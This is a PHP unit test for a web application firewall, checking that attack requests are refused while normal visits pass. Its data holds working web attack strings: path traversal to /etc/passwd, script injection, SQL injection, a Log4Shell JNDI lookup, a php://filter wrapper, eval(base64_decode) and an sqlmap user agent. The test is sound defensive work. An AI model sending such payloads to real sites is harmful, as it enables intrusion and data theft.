<?php

declare(strict_types=1);

namespace Dotify\Lumos\Tests\Unit;

use Dotify\Lumos\Http\Request;
use Dotify\Lumos\Security\Firewall;
use PHPUnit\Framework\Attributes\DataProvider;
use PHPUnit\Framework\TestCase;

final class FirewallTest extends TestCase
{
    /** @return array<string, array{string, array<string, mixed>, string, string}> */
    public static function attacks(): array
    {
        return [
            'wordpress sign-in' => ['/wp-login.php', [], '', 'path'],
            'xml-rpc' => ['/xmlrpc.php', [], '', 'path'],
            'wordpress admin' => ['/wp-admin/install.php', [], '', 'path'],
            'env file' => ['/.env', [], '', 'path'],
            'git folder' => ['/.git/config', [], '', 'path'],
            'phpunit' => ['/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php', [], '', 'path'],
            'traversal in the path' => ['/assets/../../etc/passwd', [], '', 'path'],
            'traversal in the query' => ['/', ['file' => '../../config/lumos-config.php'], '', 'query'],
            'script' => ['/search', ['q' => '<script>alert(1)</script>'], '', 'query'],
            'script encoded twice' => ['/search', ['q' => '%3Cscript%3Ealert(1)'], '', 'query'],
            'union select' => ['/', ['id' => '1 UNION ALL SELECT password FROM users'], '', 'query'],
            'or 1=1' => ['/', ['id' => "' or '1'='1"], '', 'query'],
            'sleep' => ['/', ['id' => '1 AND SLEEP(5)'], '', 'query'],
            'log4j' => ['/', ['x' => '${jndi:ldap://example.com/a}'], '', 'query'],
            'php wrapper' => ['/', ['page' => 'php://filter/resource=index.php'], '', 'query'],
            'in a key' => ['/', ['<script>' => '1'], '', 'query'],
            'nested' => ['/', ['a' => ['b' => 'eval(base64_decode("x"))']], '', 'query'],
            'scanner' => ['/', [], 'sqlmap/1.7.2#stable (https://sqlmap.org)', 'agent'],
        ];
    }

    /** @param array<string, mixed> $query */
    #[DataProvider('attacks')]
    public function testAttacksAreRefused(string $path, array $query, string $agent, string $rule): void
    {
        self::assertSame($rule, Firewall::refuses($this->request($path, $query, $agent)));
    }

    /** @return array<string, array{string, array<string, mixed>}> */
    public static function visits(): array
    {
        return [
            'front page' => ['/', []],
            'a post' => ['/blog/2026/my-first-post', []],
            'an old upload, redirected' => ['/wp-content/uploads/2020/01/photo.jpg', []],
            'certificate check' => ['/.well-known/acme-challenge/abc', []],
            'admin' => ['/admin/pages/12', ['tab' => 'seo']],
            'campaign' => ['/', ['utm_source' => 'newsletter', 'utm_campaign' => 'spring-sale', 'gclid' => 'abc-123']],
            'words that look like sql' => ['/search', ['q' => 'trade union selection and select from menu']],
            'an apostrophe' => ['/search', ['q' => "O'Reilly or 2 books"]],
            'a sleepy title' => ['/search', ['q' => 'sleep well']],
            'two dots' => ['/search', ['q' => 'wait... what']],
        ];
    }

    /** @param array<string, mixed> $query */
    #[DataProvider('visits')]
    public function testVisitsPass(string $path, array $query): void
    {
        self::assertNull(Firewall::refuses($this->request($path, $query, 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0')));
    }

    public function testItDoesNotSlowPagesDown(): void
    {
        $request = $this->request('/blog/2026/my-first-post', ['utm_source' => 'newsletter', 'page' => '2'], 'Mozilla/5.0');
        $start = hrtime(true);
        for ($i = 0; $i < 1000; $i++) {
            Firewall::refuses($request);
        }

        // ponytail: a loose bound for slow CI runners; each check takes microseconds.
        self::assertLessThan(0.5, (hrtime(true) - $start) / 1e9, 'A thousand checks take under half a second.');
    }

    /** @param array<string, mixed> $query */
    private function request(string $path, array $query, string $agent): Request
    {
        return new Request('GET', $path, '', query: $query, headers: $agent === '' ? [] : ['user-agent' => $agent]);
    }
}
